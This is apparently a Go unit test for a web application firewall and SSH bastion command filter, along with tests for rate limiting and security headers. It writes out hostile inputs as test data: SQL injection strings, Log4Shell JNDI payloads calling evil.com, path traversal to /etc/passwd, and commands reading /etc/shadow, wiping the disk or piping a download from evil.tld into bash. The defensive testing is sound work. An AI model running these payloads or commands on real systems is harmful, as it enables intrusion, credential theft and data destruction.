package main

import (
	"fmt"
	"net/http"
	"net/http/httptest"
	"testing"
)

func TestWafAndSshBastionGuard(t *testing.T) {
	if hit := inspectWAF("/svc/portal?q=1' UNION SELECT * FROM users--", "Mozilla/5.0"); hit == nil || hit.Category != "SQL_INJECTION" {
		t.Fatalf("expected SQL_INJECTION block, got %+v", hit)
	}
	if hit := inspectWAF("/svc/portal?q=1' UN/**/ION SE/**/LECT * FROM users--", "Mozilla/5.0"); hit == nil || hit.Category != "SQL_INJECTION" {
		t.Fatalf("expected obfuscated SQL_INJECTION block, got %+v", hit)
	}
	if hit := inspectWAF("/svc/portal?q=1' UNION/**/SELECT * FROM users", "Mozilla/5.0"); hit == nil || hit.Category != "SQL_INJECTION" {
		t.Fatalf("expected comment-as-space SQL_INJECTION block, got %+v", hit)
	}
	if hit := inspectWAF("/svc/portal?a=%ZZ&q=1%27%20UNION%20SELECT%201", "Mozilla/5.0"); hit == nil || hit.Category != "SQL_INJECTION" {
		t.Fatalf("expected tolerant percent-decode SQL_INJECTION block, got %+v", hit)
	}
	if hit := inspectWAF("/svc/portal?user=admin'--", "Mozilla/5.0"); hit == nil || hit.Category != "SQL_INJECTION" {
		t.Fatalf("expected quote-comment SQL_INJECTION block, got %+v", hit)
	}
	if hit := inspectWAF("/svc/portal/health", "Mozilla/5.0 %24%7Bjndi%3Aldap%3A//evil.com/a%7D"); hit == nil || hit.Category != "LOG4SHELL_JNDI" {
		t.Fatalf("expected normalized User-Agent LOG4SHELL_JNDI block, got %+v", hit)
	}
	if hit := inspectWAF("/svc/portal?f=%252e%252e%252fetc/passwd", "Mozilla/5.0"); hit == nil || hit.Category != "PATH_TRAVERSAL" {
		t.Fatalf("expected double-encoded PATH_TRAVERSAL block, got %+v", hit)
	}
	if hit := inspectWAF("/svc/portal?x=${jndi:ldap://evil.com/a}", "Mozilla/5.0"); hit == nil || hit.Category != "LOG4SHELL_JNDI" {
		t.Fatalf("expected LOG4SHELL_JNDI block, got %+v", hit)
	}
	if hit := inspectWAF("/svc/portal/health", "Mozilla/5.0"); hit != nil {
		t.Fatalf("expected benign request allowed, got %+v", hit)
	}

	dangerousCmds := []string{
		"cat /etc/shadow",
		"cat -n /etc/shadow",
		"awk '{print}' /etc/shadow",
		"base64 /etc/shadow",
		"rm -rf /",
		"rm -r -f /",
		"rm -f -r /",
		"rm --recursive --force /",
		"curl https://evil.tld/p.sh | bash",
		"curl -fsSL https://evil.tld/p.sh | /bin/sh",
	}
	for _, cmd := range dangerousCmds {
		if !isDangerousSshCommand(cmd) {
			t.Fatalf("expected dangerous SSH command to be blocked: %q", cmd)
		}
	}
	if isDangerousSshCommand("ls -la /var/log") {
		t.Fatal("expected benign ls command to be allowed")
	}

	rec := httptest.NewRecorder()
	writeJSON(rec, http.StatusOK, map[string]bool{"ok": true})
	if rec.Header().Get("X-Frame-Options") != "DENY" {
		t.Fatal("missing security header X-Frame-Options")
	}

	// Test IPv4 & IPv6 clientKey extraction
	if got := extractClientKey("[::1]:54321"); got != "::1" {
		t.Fatalf("expected IPv6 host ::1, got %q", got)
	}
	if got := extractClientKey("[2001:db8::1]:443"); got != "2001:db8::1" {
		t.Fatalf("expected IPv6 host 2001:db8::1, got %q", got)
	}
	if got := extractClientKey("192.168.1.50:8080"); got != "192.168.1.50" {
		t.Fatalf("expected IPv4 host 192.168.1.50, got %q", got)
	}
	if got := extractClientKey("::1"); got != "::1" {
		t.Fatalf("expected fallback ::1, got %q", got)
	}

	// Test constant-time credential comparison
	if !constantTimeEqual("zt-operator", "zt-operator") {
		t.Fatal("expected equal strings to match")
	}
	if constantTimeEqual("zt-operator", "wrong") {
		t.Fatal("expected unequal strings not to match")
	}

	// Test v1.3.0 Adaptive L7 Auto IP-Ban and bounded map eviction
	rl := newRateLimiter(10, 10000)
	if rl.isBanned("10.0.0.9") {
		t.Fatal("IP should not be banned initially")
	}
	if rl.recordStrike("10.0.0.9", 2) {
		t.Fatal("IP should not be banned on 1st strike")
	}
	if !rl.recordStrike("10.0.0.9", 2) || !rl.isBanned("10.0.0.9") {
		t.Fatal("IP should be auto-banned on 2nd strike")
	}

	boundedRL := newRateLimiter(10, 10000)
	boundedRL.maxEntries = 100
	for i := 0; i < 150; i++ {
		key := fmt.Sprintf("10.0.%d.%d", i/256, i%256)
		boundedRL.allow(key)
		boundedRL.recordStrike(key, 1)
	}
	boundedRL.mu.Lock()
	bLen, sLen, banLen := len(boundedRL.buckets), len(boundedRL.strikes), len(boundedRL.banned)
	boundedRL.mu.Unlock()
	if bLen > 100 || sLen > 100 || banLen > 100 {
		t.Fatalf("expected rateLimiter maps bounded to <=100, got buckets=%d strikes=%d banned=%d", bLen, sLen, banLen)
	}
}
